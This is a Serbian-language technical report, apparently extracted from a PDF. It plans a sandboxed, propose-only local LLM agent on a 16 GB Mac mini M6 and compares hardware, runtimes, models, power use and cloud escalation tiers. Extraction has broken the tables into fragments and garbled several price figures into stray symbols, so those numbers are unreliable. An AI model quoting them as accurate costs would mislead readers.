

=== page 1 ===
Lokalni 24/7 agent na Mac mini M6 (16
GB) za luka-ai-hub: arhitektura, modeli,
eskalacija i pravni okviri
Ocena isplativosti: DELIMIČNO DA (uslovno da — uz jasno razdvajanje determinističkih
skripti od lokalnog modela). Pokretanje lokalnog 24/7 agenta na računaru Mac mini M6 sa 16
GB objedinjene memorije u decembru 2026. godine tehnički je i ekonomski opravdano za
uloge čuvara/čistača (watchdog + janitor) i jeftinog rutera prvog prolaza, ali pod dva tvrda
uslova. Prvo, najveći deo rutinskog nadzora (po našoj inženjerskoj proceni oko polovine do dve
trećine svih provera) treba da izvršavaju obične determinističke Node 22 / launchd skripte bez
ikakvog LLM-a, kako bi lokalni model obrađivao samo nestrukturisan tekst. Drugo, morate
prihvatiti realne domete klase od 4B–9B parametara i odustati od automatizovanog
prebacivanja između tri Google AI Pro naloga, jer su ažurirani Google Antigravity uslovi
korišćenja od 30. novembra / 1. decembra 2026. izričito povukli crvenu liniju oko rotacije i
paralelnog korišćenja više potrošačkih naloga na istoj mašini1
.
Vaš opis hardvera odgovara stvarnom serijskom modelu: Apple je najavio 2-nanometarski M6
25. avgusta 2026, a Mac mini M6 je počeo da se isporučuje 22. septembra 20262
. Međutim,
osnovna verzija od 16 GB ima nižu memorijsku propusnost (153 GB/s) od konfiguracija sa 24
GB i 32 GB (170 GB/s)5
. Kada se odbije prostor za macOS 26 Tahoe, luka-ai-hub, SQLite i dve
aktivne CLI sesije (claude i agy), realan bezbedan budžet za rezidentni model i KV keš iznosi
7,8–10,5 GB — dovoljno za jedan odličan hibridni model od 9B bez svopovanja, ali nedovoljno
za klase od 20B–35B7
. Ako mašinu još niste kupili, prelazak na 24 GB RAM / 512 GB SSD (
200 u odnosu na 16/512 i +$400 u odnosu na baznih $899 za 16/256)
1. 299, 𝑜𝑑𝑛𝑜𝑠𝑛𝑜 +
otključava i punu propusnost od 170 GB/s i klasu brzih MoE modela od 26B–35B (Gemma 4
26B-A4B, Qwen3.6-35B-A3B)6
.
Jedna rangirana preporuka za 16 GB Mac mini M6 (decembar 2026):
●
Izvršno okruženje (runtime): llama-server (llama.cpp v1.0+, MIT) kao primarni izbor,
zbog determinističke gornje granice RAM-a, najzrelijeg gramatičkog JSON Schema izlaza
(<0,05 s kompilacija gramatike),
~100 MB baznog otiska u mirovanju, podrške za Metal 4
Tensor API na M6 GPU akceleratorima i nultog tihog drift-a verzija10
. Drugi izbor (ako
preferirate katalog modela): Ollama v0.40.21+ uz stroga ograničenja memorije i oprez
zbog prijavljenog MLX JSON Schema baga (#18567)15
.
●
Rezidentni lokalni model: Jedan stalno učitan model — Qwen3.5-9B (Q4
_
K
_
M GGUF,
~5,7 GB težina; ~6,8–7,3 GB ukupno na 32K konteksta sa q8
_
0 KV kešom) sa
podrazumevano isključenim režimom dugog razmišljanja (enable
_
thinking=false) za brzo
rutiranje, jer njegova hibridna Gated DeltaNet arhitektura kešira samo 8 od 32 sloja9
. Ako
sistem pod istovremenim opterećenjem uđe u žuti memorijski pritisak, spustite se na
Qwen3.5-4B (~3,8 GB ukupno) umesto zamene modela na disku9
.
●
Orkestracija i bezbednost (propose-only): Bez teških okvira i bez MCP servera za

=== page 2 ===
GitHub (izbegavajte OpenClaw sa 543 CVE propusta i GitHub MCP zbog strukturnog
rizika krađe privatnih repoa)21
. Koristite launchd + mali Node 22 radnik + postojeću
SQLite WAL bazu (BEGIN IMMEDIATE red poslova + FTS5 pretraga bez vektorske baze) +
uslovno ETag / If-None-Match prozivanje GitHub REST API-ja bez javnog webhook-a23
.
Pokrenite lokalnog radnika pod neprivilegovanim macOS korisnikom (hubwatch) unutar
Anthropic sandbox-runtime (srt) (uz eksplicitan denyRead i pf izlazno pravilo), gde
lokalni LLM ima nula alata, a svaki izlaz prolazi Zod validaciju i piše se samo u SQLite
predloge, .hub/outbox/ i append-only revizioni dnevnik (chflags uappnd)26
.
●
Politika eskalacije u 4 nivoa: Nivo 0 (determinističke skripte za zdravlje hub-a, kvote,
zastarele grane i mehanička neslaganja STATE.md) -> Nivo 1 (lokalni Qwen3.5-9B za CI
trijažu, jutarnji brifing i rutiranje/pakovanje konteksta) -> Nivo 2 (jeftini nivoi postojećih
pretplata samo za dvosmislene ili dugačke zadatke: primarno claude -p --safe-mode
--restricted --tools ""
--model haiku --effort low na Haiku 5.5, ili --bare sa uključenim
Console API kreditima ako ste na Max/Ultra; sekundarno agy -p --model
gemini-4-hydrogen --effort low --mode plan isključivo na jednom sekundarnom
Google AI Pro nalogu bez telemetrije)29
-> Nivo 3 (isključivo predlog vama da ručno
pokrenete Sonnet 5.5, Opus 5.5 ili Gemini 4 Neon/Carbon).
Hardver, izvršna okruženja i lokalni modeli na 16 GB
Verifikacija hardvera: Mac mini M6 (16 GB) i realan budžet memorije
Apple je 25. avgusta 2026. predstavio novu liniju Mac mini računara sa čipovima M6 i M5 Pro, a
isporuke su počele 22. septembra 20262
. Model koji ste opisali postoji tačno pod tim nazivom
(Mac mini M6, A3534 / EMC 9032) u tri osnovne serijske konfiguracije: 16 GB / 256 GB ($899),
16 GB / 512 GB ($1.099) i 24 GB / 512 GB ($1.299), uz opciju nadogradnje do 32 GB RAM-a i 2
TB SSD-a6
. SoC Apple M6 izrađen je u 2-nanometarskom procesu i sadrži 12-jezgarni CPU (2
„super“ jezgra do ~4,8 GHz, 4 jezgra za performanse i 6 za efikasnost), 12-jezgarni GPU sa po
jednim ugrađenim Neural Accelerator blokom u svakom GPU jezgru, dvostruki 16-jezgarni
Neural Engine (ANE), PCIe 4.0 SSD sa sekvencijalnim čitanjem blizu 7 GB/s, standardni 2,5 Gb
Ethernet, Wi-Fi 7 i tri Thunderbolt 4 porta4
.
Tri tehničke činjenice direktno određuju šta na ovoj mašini radi udobno 24/7, a gde nastaje usko
grlo. Prva je asimetrija memorijske propusnosti po RAM slojevima: zvanična Apple tehnička
specifikacija i baza EveryMac potvrđuju da konfiguracija od 16 GB ima 153 GB/s, dok verzije sa
24 GB i 32 GB imaju 170 GB/s5
. Pojedini prikazi u medijima (npr. Layer3Labs, 26. novembar
2026, i MindStudio, 22. septembar 2026) navode 170 GB/s samo uz 32 GB model36
, ali
Apple-ove kolone za serijske modele pokazuju da već treća konfiguracija (24 GB) dobija 170
GB/s5
. Nezavisni STREAM test na M6 32 GB (MindStudio, septembar 2026) izmerio je realnih
143–144 GB/s (~84,4% deklarisanih 170 GB/s), što po proporciji za 16 GB verziju daje procenu
od oko ~129 GB/s efektivne memorijske propusnosti9
.
Druga činjenica je podela posla između GPU akceleratora i ANE-a. Svi vodeći otvoreni LLM
motori (llama.cpp, MLX, Ollama) izvršavaju modele na GPU-u putem Metal 4 Tensor API-ja (koji
koristi nove matrične Neural Accelerators u svakom GPU jezgru), a ne na Neural Engine-u, jer
ANE nema javni skup instrukcija i zahteva zatvorene Core ML grafove38
. Zahvaljujući tim GPU

=== page 3 ===
jedinicama, M6 donosi dramatičan skok u obradi ulaznog prompta (prefill): MindStudio je na M6
32 GB izmerio 742 tok/s na 9B Q4K GGUF modelu u llama.cpp naspram 210 tok/s na M4 (3,5x
brže, uz pad vremena do prvog tokena sa 2,5 s na 721 ms; Apple u sopstvenom marketingu za
LM Studio navodi do 4,8x brži prefill)37
. Suprotno tome, generisanje izlaznih tokena (decode)
ograničeno je propusnošću memorije, pa je na istom testu poraslo umerenije — sa 18 na 26,9
tok/s37
. Za čuvara i rutera koji gutaju hiljade tokena CI logova a vraćaju 200–400 tokena
JSON-a, upravo je taj brzi prefill najveća praktična prednost M6 čipa.
Treća činjenica je realna raspoloživa memorija na macOS 26 Tahoe. Na Mac računarima sa
≤36 GB RAM-a, macOS podrazumevano ograničava GPU wired memoriju na oko 66%–74%
ukupnog RAM-a (~10,66 GB na 16 GB)9
. Iako naredba sudo sysctl iogpu.wired
_
limit
_
mb=
...
može privremeno da podigne ovaj plafon (resetuje se pri restartu), na 16 GB sistemu podizanje
granice blizu fizičkog maksimuma izgladnjuje jezgro i pokreće teško svopovanje44
. Realno
bazno zauzeće bez LLM-a obuhvata: aktivnu memoriju macOS 26 Tahoe nakon odbitka
oslobodivog disk-keša (~3,5–4,5 GB, uz oprez zbog dokumentovanih curenja u autofill
podsistemu i Electron aplikacijama na macOS 26)46
, Node 22 + Hono + SQLite + radnik
(~0,3–0,6 GB), Tailscale/SSH (~0,2 GB) i 1–2 zdrave sesije claude / agy CLI-ja (~0,8–1,8 GB,
imajući u vidu da Node.js proces Claude Code-a u dugim sesijama može narasti preko 2,5 GB
ako se ne restartuje)9
. To ostavlja 7,8–10,7 GB ukupne rezerve9
— dakle vaša procena od 8–10
GB je precizna, a bezbedan 24/7 cilj za rezidentni model + KV keš + server je ≤7,5–8,5 GB
kako bi memory_pressure ostao zelen bez svopa. Takođe imajte na umu da osnovni 256 GB
SSD brzo postaje tesan za lokalne težine, git worktree-ove i logove; 512 GB je mnogo
komfornija baza51
.

=== page 4 ===
￼

=== page 5 ===
Poređenje lokalnih izvršnih okruženja na Apple Silicon-u (stanje:
decembar 2026)
Tokom 2026. lokalna okruženja za macOS prošla su kroz duboku promenu: Ollama v0.40.0 (25.
septembar 2026) postavila je Apple-ov MLX za podrazumevani motor na podržanim
arhitekturama53
, LM Studio je uveo bezglavi daemon llmster (januar 2026)55
, llama.cpp je 13.
novembra 2026. stigao do stabilnog izdanja v1.0.0 sa semantičkim verzioniranjem i FP8 KV
kešom12
, dok su se za Apple Silicon pojavili oMLX (SSD KV keš), Inco Splash i Mirai uzu56
.
Okruže
nje
(verzija
/ datum
izvora)
Motor i
licenca
Bazni
RAM u
mirova
nju
Alati i
JSON
Schem
a
Ponovn
a
upotre
ba KV /
prompt
keša
Ponaša
nje u
mirova
nju i
launch
d
OpenAI
/
Anthro
pic API
Ključna
mana
za 24/7
na 16
GB
llama-s
erver
(llama.
cpp
v1.0.0,
13. nov
2026)10
C/C++
Metal 4
Tensor
API
(MIT)
~100
MB
Najpou
zdaniji
(gramat
ički
JSON
Schema
<0,05 s)
RAM
prompt
keš,
eksplicit
no
ograniči
v
(--cach
e-ram)
Stalno
rezident
an (ili
llama-s
wap);
čist
launchd
plist
OpenAI
(/v1/*);
stabilni
HTTP
Nema
ugrađe
n
katalog
modela;
dekodir
anje
~10–15
%
sporije
od
čistog
MLX-a59
Ollama
(v0.40.
21, 4.
dec
2026)15
MLX
podraz
umevan
o +
llama.c
pp
GGUF
(MIT)
~100–2
00 MB
Podrža
n
(format
), ali
prijavlj
en MLX
JSON
Schem
a bag
beskon
ačnih
razmak
Snapsh
ot keš
(jun
2026);
na
GGUF
skriveni
8 GiB
RAM
keš
(#18264
Gasi
model
posle 5
min
(OLLA
MA
_
KE
EP
_
ALIV
E=-1);
brew
service
s
OpenAI
+
Anthrop
ic
(/v1/me
ssages,
bez
/count
_
t
okens)
Podrazu
mevani
konteks
t 4K na
<24 GiB;
3
ozbiljna
CVE-a u
2026.
na
model-
API

=== page 6 ===
a
(#1856
7)
) rutama;
serijski
MLX do
0.40.161
6
oMLX
(v0.8.5,
4. dec
2026)57
Apple
MLX +
Python
FastAPI
(Apach
e 2.0)
Viši
(Python
+
engine
pool)
Funkcije
preko
mlx-lm;
gramati
ka traži
omlx[gr
ammar]
Vrući
RAM +
hladni
SSD KV
keš
(preživlj
ava
restart)
Per-mo
del TTL,
LRU,
--mem
ory-gua
rd safe,
brew
service
s
OpenAI
+
Anthrop
ic
(/v1/me
ssages)
Mlad
projeka
t (mart
2026,
jedan
glavni
autor);
trošenje
SSD-a
bez
limita;
uzvodni
MLX
headles
s
bagovi5
7
LM
Studio
+
llmster
(v0.4.2
8, 31.
okt
2026)55
MLX +
llama.c
pp +
Splash
(Zatvor
en kod)
~300–6
00 MB
(GUI);
niže za
llmster
JSON
Schema
, alati,
MCP, 4
paraleln
a slota
na MLX
KV
checkp
ointing
(MLX
1.8.5)
JIT
učitava
nje, Idle
TTL,
Auto-Ev
ict; lms
daemo
n up
OpenAI
+
Anthrop
ic + API
tokeni
Vlasnič
ki
zatvore
n kod;
GGUF
paket
2.21
ranije
promaši
o Metal
4
Tensor
API na
M514
mlx
_
lm.
server
(v0.32.
Referen
tni
Apple
Nizak–s
rednji
(Python
Bez
ugrađe
nog
In-RAM
prefiks
keš (31
Nema
auto-ist
ovariva
Osnovn
i
OpenAI
Nema
--ctx
limit

=== page 7 ===
2, 16.
okt
2026)64
MLX
Python
(MIT)
) gramati
čkog
JSON
Schema
ogranič
enja
s -> 3,4
s na 8K)
nje;
ručni
launchd
(zvanič
no „nije
za
produk
ciju“)
(KV keš
raste do
OOM
pada
sistema
);
baferov
anje
umesto
strimov
anja64
vllm-ml
x
(v0.5.0
, 17. sep
2026)76
Apple
MLX
Python
(Apach
e 2.0)
Srednji–
viši
(Python
+
batcher
)
19
parsera
alata +
striktan
JSON
Schema
Prefix-tr
ie keš +
kontinu
alno
grupisa
nje
Ručni
launchd
preko
uv;
/metrics
OpenAI
+
Anthrop
ic
Suvišna
složeno
st za
jednog
korisnik
a sa
serijski
m
redom;
mala
zajedni
ca
(~1,7K
zvezdic
a)76
Inco
Splash
(v1.7.x,
nov
2026) /
Mirai
uzu
(v0.7.7,
okt
2026)56
Prilagođ
eni
Metal
kerneli
+
DFlash
2 /
spekula
cija
(Apach
e 2.0 /
MIT)
Nizak Ogranič
eno na
podrža
ne
porodic
e
Splash:
123 ms
na 32K;
uzu:
eksperi
mentaln
o
CLI /
aplikacij
a
OpenAI
(Splash
i
Anthrop
ic)
Splash
zahtev
a
≥24–36
GB
RAM i
ne
pokriva
4B–9B
modele;
uzu
prema
navodi
ma

=== page 8 ===
proizvo
đača
postiže
92+
tok/s na
16 GB
M5 za
Qwen3.
5-9B, ali
je mlad i
koristi
sopstve
ni
format
težina58
Iz ugla pouzdanog 24/7 rada na tesnih 16 GB, naša inženjerska procena daje prednost čistom
llama-server (llama.cpp v1.0+) ispred Ollame. Iako je Ollama v0.40+ najbrži put do prvog
pokretanja modela, u bezglavom 24/7 radu na 16 GB nosi četiri konkretne zamke zabeležene u
drugoj polovini 2026: (1) podrazumevani prozor konteksta je samo 4K ispod 24 GiB i OpenAI
endpoint /v1/chat/completions ne prihvata options.num
_
ctx16; (2) podproces llama-server u
Ollami alocira skrivenih 8 GiB RAM prompt-keša koje ollama ps ne prikazuje (ollama#18264),
tiho gurajući 16 GB Mac u žuti pritisak i swap60; (3) na MLX motoru prijavljen je bag gde
strukturisani JSON Schema izlaz ne završava generisanje nego beskonačno emituje razmake
(ollama#18567), a nezavisno testiranje Ollama Herd iz oktobra 2026. zabeležilo je da se pojedini
modeli kroz Ollamu zaglavljuju (npr. glm-4.7-flash koji u 89% poziva nije završio normalno, dok
je na čistom MLX-u odgovarao za 2,93 s)17; i (4) Ollama je tokom 2026. imala tri ozbiljna CVE
propusta na rutama za upravljanje modelima (CVE-2026-103663, CVE-2026-7482,
CVE-2026-108836), uz privremeno dupliranje modela na disku pri migraciji u v0.40.0–0.40.261
.
Suprotno tome, llama-server je jedan C++ binarni fajl koji pod launchd pokrećete sa potpuno
eksplicitnim, zaključanim budžetom memorije (--host 127.0.0.1 --port 11435 --ctx-size 32768
--parallel 1 --flash-attn on -ctk q8
_
0 -ctv q8
_
0 --cache-ram 1024), gde gramatičko
ograničavanje JSON Schema radi sa zanemarljivom latencijom (<0,05 s)10
, Metal 4 Tensor API
aktivno koristi GPU akceleratore (has tensor = true)14
, a lokalni .gguf fajl sa SHA-256 hešom
garantuje da nikakva automatska nadogradnja neće promeniti ponašanje. Opciono
zaključavanje težina u RAM (--mlock ili --load-mode mmap+mlock u zavisnosti od izdanja83)
uključite tek kada potvrdite zelenu zonu memory_pressure pod punim radnim opterećenjem.
Cena koju plaćate za tu predvidivost je mala: na bazi od 153 GB/s llama.cpp generiše ~22 tok/s
naspram ~25 tok/s na MLX-u59
, što je za 300 JSON tokena razlika od nepune dve sekunde. Ako
ipak izaberete Ollamu zbog komfora, obavezno zaključajte OLLAMA
_
HOST=127.0.0.1,
OLLAMA
_
NO
_
CLOUD=1, OLLAMA
_
CONTEXT
_
LENGTH=32768,
OLLAMA
_
KV
_
CACHE
_
TYPE=q8
_
0, OLLAMA
_
NUM
_
PARALLEL=1,

=== page 9 ===
OLLAMA
_
MAX
_
LOADED
_
MODELS=1, OLLAMA
_
KEEP
_
ALIVE=-1 i
LLAMA
_
ARG
_
CACHE
_
RAM=1024, i za JSON šeme koristite -q4
_
K
_
M GGUF tag ako MLX
pokaže zaglavljivanje43
.
Poređenje open-weight modela za 8–10 GB rezidentne memorije
(decembar 2026)
Model,
izdavač i
licenca
(datum
izdanja /
izvora)
Kvantiza
cija i
veličina
težina
KV keš @
32K
(FP16 /
q8
_
0)
Ukupno
@ 32K
(q8
_
0 KV
+ 0,55
GB)
Brzina na
153 GB/s
(M6 16
GB
procena
/ M5
mera)
Benčmar
ci bliski
zadacim
a (alati,
instrukcij
e, dugi
kontekst
)
Ocena
za
čuvara i
rutera
Qwen3.5
-9B
(Alibaba,
feb–mar
2026;
Apache
2.0)9
Q4
_
K
_
M
GGUF:
5,68 GB
(MLX-4bi
t 6,0 GB;
Ollama
-mlx 8,9
GB)19
1,07 GB /
~0,55 GB
(hibrid:
8/32
sloja)
~6,8–7,3
GB
22–25
tok/s
(izmeren
o na M5
153 GB/s;
~31 MTP)9
BFCL-V4:
66,1
(Qwen);
τ²
-Bench
Telecom:
86,8% /
85,1%
(AA);
IFBench:
66,7%
(razm.) /
37,8%
(bez);
AA-LCR:
70,0%
(razm.) /
46,0%
(bez)19
#1
Primarni
izbor.
Najbolji
odnos
kvaliteta
alata/rutir
anja i
malog
hibridnog
KV keša;
ugasite
thinking
po
difoltu88
Gemma
4 12B
Unified
(Google,
3. jun
2026;
Apache
QAT 4-bit
/ NVFP4:
6,7–7,6
GB
~1,0–1,1
GB /
~0,55 GB
(5:1 SWA
+ KV
deljenje)
~8,4–9,2
GB
~17–18
tok/s
(procena
10–18 na
M5; ~27
MTP)9
Tau2
prosek:
69,0%;
MMLU-P
ro: 77,2%
(Google);
lokalni
#2
Rezerva.
Bolja
4-bit QAT
otpornos
t i lepša
proza, ali

=== page 10 ===
2.0)8 llama.cpp
test:
BFCL
simple
0,950
čak i uz
4-bit KV
keš18
ostavlja
tanju
RAM
rezervu
na 16 GB
Qwen3.5
-4B
(Alibaba,
feb–mar
2026;
Apache
2.0)9
Q4
_
K
_
M:
2,74 GB
(Ollama
3,3–4,0
GB)
1,07 GB /
~0,55 GB
(hibrid)
~3,8–4,3
GB
~41–49
tok/s
(procena;
~64 MTP)
BFCL-V4:
50,3;
TAU2-Be
nch:
79,9;
IFBench:
59,2
(Qwen);
IFStruct
bez
gramatik
e:
36,25%
(Liquid
AI)19
#3 Laka
rezerva.
Bezbeda
n izbor
ako dva
teška CLI
agenta +
hub
popune
RAM
Gemma
4 E4B
(Google,
2. apr
2026;
Apache
2.0)8
QAT
4-bit:
4,5–5,0
GB
0,56 GB /
~0,28 GB
(SWA +
deljenje)
~5,8–6,0
GB
~26–27
tok/s
(procena;
~38 MTP)
Tau2
prosek:
42,2%;
MMLU-P
ro: 69,4%
(Google)
—
zaostaje
37,7
poena za
Qwen3.5
-4B na
TAU218
Vredi
samo ako
agentu
zatreba
nativna
obrada
glasovnih
beleški
Granite
4.2 8B
(IBM, 25.
Q4
_
K
_
M:
5,35 GB
5,37 GB /
~2,75 GB
(gusti
~8,7 GB
(10,9 GB
FP16)
~17–25
tok/s
(procena;
IFBench:
79,33;
BFCL-V4:
Sjajan za
kratke
instrukcij

=== page 11 ===
avg 2026;
Apache
2.0)9
40/40
slojeva)
pada na
32K)
52,39;
τ³
-bench
: 66,34;
LiveCod
eBench
v6: 73,24
(IBM)19
e (<8K),
ali
ogroman
KV keš
guši 16
GB pri
dugim CI
logovima
Ministral
3 8B
(Mistral,
dec 2025;
Apache
2.0)9
Q4
_
K
_
M:
5,20 GB
4,56 GB /
~2,34 GB
(gusti
34/34
slojeva)
~8,1 GB
(10,0 GB
FP16)
~18–26
tok/s
(procena)
Nativo
JSON/fun
kcije;
GPQA:
66,8
(Reasonin
g,
Mistral)18
Starija
generacij
a; 4x veći
KV keš
od
Qwen3.5
-9B
gpt-oss-
20b
(OpenAI,
Apache
2.0)7
MXFP4:
12,08 GB
(Apple
mera;
Ollama 14
GB)
0,75 GB /
~0,41 GB
(MoE
3,6B akt.)
~13,0 GB
(NE
staje)
~52–61
tok/s
(teorijski
bez
svopa)
Snažno
rezonova
nje i
pozivanje
alata
NEREAL
NO za
24/7 na
16 GB:
probija
budžet
čim radi
macOS +
hub i tera
sistem u
swap8
Važno je pažljivo pročitati nijanse i neslaganja između izvora kod prva dva kandidata. Alibaba u
novijim serijama Qwen3.6 i Qwen3.8 (avgust 2026) nije objavila otvorene modele manje od 27B,
pa Qwen3.5-9B ostaje najaktuelniji Qwen za 16 GB klasu91
. Izvori se razilaze oko direktnog
dvoboja Qwen3.5-9B naspram Gemma 4 12B: testovi zajednice na r/LocalLLaMA i BetterClaw
(SWE-bench Verified: 53,2 vs 44,2) daju prednost Qwen-u na 5 od 8 zajedničkih benčmarka i u
kodiranju uz manji RAM otisak, dok BetterClaw i Remynd ističu da Gemma 4 12B QAT stabilnije
drži duge lance koraka i lepše piše sažetke na 4-bit kvantizaciji8
. Za vaš specifični profil (8–10
GB plafon + JSON rutiranje + dugački CI logovi), Qwen3.5-9B pobeđuje prvenstveno zbog
~1,5–2 GB uštede u RAM-u i hibridnog KV keša koji jedva raste na 32K kontekstu19
. Pritom
obratite pažnju na dva praktična detalja: prvo, Ollama bibliotečki paket qwen3.5:9b-mlx teži čak
8,9 GB jer nosi pune multimodalne težine86
, dok Q4
_
K
_
M GGUF teži 5,68 GB (a preskakanje
vision enkodera dodatno oslobađa RAM)19; drugo, nezavisni Artificial Analysis testovi pokazuju

=== page 12 ===
da isključivanje razmišljanja spušta Qwen3.5-9B na IFBench sa 66,7% na 37,8%85
, dok uključeno
razmišljanje ume da podigne latenciju (47,6 s naspram 1,05 s na API-ju19) ili uđe u beskonačnu
petlju bez Alibabinih parametara (presence
_penalty=1.5)88
. Zbog toga koristite
enable
_
thinking=false za kratko klasifikaciono rutiranje sa gramatičkim JSON-om (čime se
eliminiše problem slabog nevođenog formatiranja kakav je zabeležio IFStruct11), a ograničeni
thinking (max
_
tokens=1200, presence
_penalty=1.5) uključite samo za težu CI trijažu.
Šta NIJE realno lokalno na 16 GB: Nijedan model klase 20B+ (gpt-oss-20b, Gemma 4
26B-A4B, Qwen3.8-27B, Qwen3.6-35B-A3B, Muse Glimmer 30B, Inkling 2 Mini) ne može
pouzdano raditi kao 24/7 rezidentni servis uz aktivan hub i CLI agente — ulazak u SSD swap ruši
generisanje sa 25–40 tok/s na 1–2 tok/s98
. Na nivou kvaliteta, ni 9B ni 12B lokalni modeli ne mogu
pouzdano da sprovode duboku višefajlovsku reviziju koda (Qwen3.5-9B postiže tek 0,5% na
Terminal-Bench 4.0 i 24,2% na Terminal-Bench Hard85), ne mogu da zamene frontier modele za
složeno planiranje i ne mogu sami da se odbrane od prompt injection-a (nezavisni pi-bench test
od 30. oktobra 2026. zabeležio je da otvoreni modeli u proseku poslušaju ubačenu zlonamernu
instrukciju u 74% pokretanja100).
Jedan rezidentni model naspram zamene modela i 24/7 termika /
potrošnja
Na 16 GB Mac mini-ju preporuka je nedvosmislena: jedan stalno učitan model (Qwen3.5-9B),
bez automatske zamene (model swapping). Razlog je jednostavan: na 16 GB ne postoji
smislen „veći“ model koji bezbedno staje za povremeno učitavanje (Gemma 4 12B je preblizu
po kvalitetu da opravda zamenu, dok 20B–26B klasa izaziva svopovanje8). Svako hladno
učitavanje modela od 5,7–7,4 GB sa M6 SSD-a (~6–7 GB/s) uz inicijalizaciju Metal grafova košta
procenjenih 2,5–6 sekundi, potpuno briše topli RAM prefiks-keš (dodajući 8–22 s ponovnog
prefill-a na 8K–16K kontekstu) i stvara privremene memorijske pikove koji destabilizuju
paralelne sesije9
. Kada 9B model nije dovoljan, eskalacija na jeftini oblačni nivo daje mnogo veći
skok u kvalitetu uz nula lokalnog RAM opterećenja.
Što se tiče 24/7 potrošnje, latencije i termike, Mac mini M6 je izuzetno pogodan za stalni rad.
Zvanična Apple tabela (2026) za M6 16 GB / 256 GB navodi 4 W u mirovanju, 70 W
maksimalno (14–239 BTU/h) i 5 dBA buke u mirovanju (praktično nečujno)5
. Nezavisna
merenja iz septembra–novembra 2026. pokazuju da bezglavi M6 u mirovanju vuče ~1–4 W
(~0,9–1,0 W bez periferija,
~2–4 W sa mrežom i osnovnim procesima104), dok je MindStudio pod
100% kontinuiranim GPU LLM opterećenjem izmerio maksimalno 38 W (niže od 44 W na
M4) uz temperature kućišta od 33–36 °C37
. Notebookcheck je pod kombinovanim sintetičkim
CPU+GPU opterećenjem zabeležio pik od 74 W koji se smiruje na ~55 W uz veoma tih rad, dok
je PCMag primetio da se ventilator pod teškim benčmarkom čuje „otprilike kao mala grejalica“
— što u kratkim rafalima čuvara gotovo nikada nećete dostići35
. Sa realnim radnim ciklusom od
150 do 600 lokalnih poziva dnevno (20–100 minuta aktivnog GPU-a, tj. 1,4%–7% dana),
prosečna 24/7 potrošnja iznosi 4,0–5,9 W, odnosno 35–52 kWh godišnje — tek ~ 9,50
6, 40–
godišnje po zvaničnoj EIA prosečnoj ceni u SAD iz jula 2026. (18,3 ¢/kWh), odnosno približno
€9–€15 godišnje po tipičnim zapadnoevropskim tarifama (~€0,25–0,28/kWh) i još manje po
nižim regionalnim tarifama9
.

=== page 13 ===
Postojeće pretplate, bezglavi CLI pozivi i politika
eskalacije
Jeftini nivoi vaših postojećih pretplata (stanje: decembar 2026)
Iako ADR 0013 isključuje nove plaćene API ključeve, promene u modelima i uključenim kreditima
tokom oktobra i novembra 2026. značajno poboljšavaju ekonomiju vaših postojećih pretplata:
1.
Anthropic Claude Code (claude CLI) — Haiku 5.5 i uključeni API krediti na Max/Ultra:
Anthropic je 7. oktobra 2026. objavio Claude Haiku 5.5 (claude-haiku-5-5, zahteva
Claude Code v2.1.293+), prvi Haiku model sa svih pet nivoa --effort (low, medium [difolt],
high, xhigh, max; stari Haiku 4.5 uopšte nije podržavao --effort)31
. Po zvaničnom API
cenovniku, Haiku 5.5 košta $0,10 / 1M ulaznih, $0,50 / 1M izlaznih i $0,01 / 1M keširanih
tokena za prompte do 100.000 tokena — 90% jeftinije od Haiku 4.5 i 40x jeftinije od
Opus 5.5 ( 20)31
. Obratite pažnju na dve stvari: preko praga od 100K tokena cena skače
4/
5x ( 2,50), a Haiku 5.5 po difoltu koristi adaptivno razmišljanje i novi tokenizator, pa
0, 50/
držite eskalacije ispod 20K–40K tokena i uvek parsirajte strukturisani JSON31
. Ključna
razlika zavisi od toga koji lični plan plaćate: Claude Pro ($20/mes.) nema uključene API
kredite i svako pokretanje claude -p deli 5-satni i nedeljni limit sa interaktivnim radom (uz
prijave korisnika da su Pro limiti u 2026. osetno tesni)32; nasuprot tome, od 7. oktobra
2026. planovi Claude Max ($100/mes., ranije Max 5x) i Claude Ultra ($200/mes.,
ranije Max 20x) uključuju $100 odnosno $200 mesečnih Console API kredita bez
doplate (jednokratno se povezuju u Settings -> Billing -> Link organization, ne prenose se
u sledeći mesec i uopšte ne troše interaktivnu pretplatnu kvotu ako pozivate claude
--bare -p sa ključem te organizacije uz ugašen overage)32
.
2.
Praćenje Claude kvote bez 429 blokada: Ne prozivajte nedokumentovani GET
/api/oauth/usage — prema brojnim prijavama na anthropics/claude-code (#31637,
#31021), taj endpoint vraća trajne HTTP 429 greške čak i pri prozivanju na 10–30
minuta119
. Umesto toga, od Claude Code v2.1.80+, konfigurišite statusLine skriptu u
~/.claude/settings.json: Claude Code posle svakog odgovora šalje JSON na njen
standardni ulaz sa poljima rate
_
limits.five
_
hour.{used
_percentage, resets
_
at} i
rate
_
limits.seven
_
day.{used
_percentage, resets
_
at} bez ijednog dodatnog API poziva119
.
Skripta treba samo atomski da osveži lokalni JSON fajl koji čuvar pasivno čita.
3. Google Antigravity (agy CLI) na Google AI Pro ($19,99/mes.): Antigravity je 18. juna
2026. zamenio potrošački Gemini CLI124
. Od 12. novembra 2026, najštedljiviji model na
Google AI Pro planu je Gemini 4 Hydrogen (gemini-4-hydrogen, nivoi low do xhigh; stari
Gemini 3.8 Flash je od decembra 2026. ograničen na Enterprise plan)30
. U javnom testu
jednog programera od 13. novembra 2026, kompletan zadatak kodiranja na Hydrogen
high potrošio je samo 0,67% 5-satne i 0,20% nedeljne kvote (~4x štedljivije i >5x brže
od 3.8 Flash high, dok xhigh troši ~4x više od high)125
. Za kratki bezalatni Nivo-2 poziv na
low naporu, procenjujemo potrošnju ispod ~0,1%–0,2% 5-satne kvote, ali to morate
izmeriti sami jer Google ne objavljuje tačne formule126
. Nikada ne koristite Claude Opus
5.5 unutar agy-ja za nadzor — u istom testu jedan poziv je potrošio 9,62% 5-satne i

=== page 14 ===
5,08% nedeljne kvote125
. Obavezno u /config na svakom ličnom agy profilu isključite
Enable Telemetry kako se vaš kod i logovi ne bi koristili za obuku i ljudsku recenziju33
. Za
praćenje kvote koristite agy usage --json (v1.5.22+) retko (na 30–60 min samo za aktivni
nalog) ili pasivno čitanje lokalnih sesija preko kqueue (obrazac alata agy-usage-stats, 0%
CPU i bez mrežnih poziva)30
. (Informativna napomena uz poštovanje ADR 0013: svaki
Google AI Pro plan uključuje i $10/mes. u Google Cloud / Gemini API kreditima preko
AI Studio-a od 13. novembra 2026, ali aktivacija traži jednokratni Prepay depozit koji je po
dokumentaciji $5, dok su pojedini korisnici krajem novembra / početkom decembra
prijavljivali zahtev za $30132
. Naša preporuka se ne oslanja na taj ključ.)
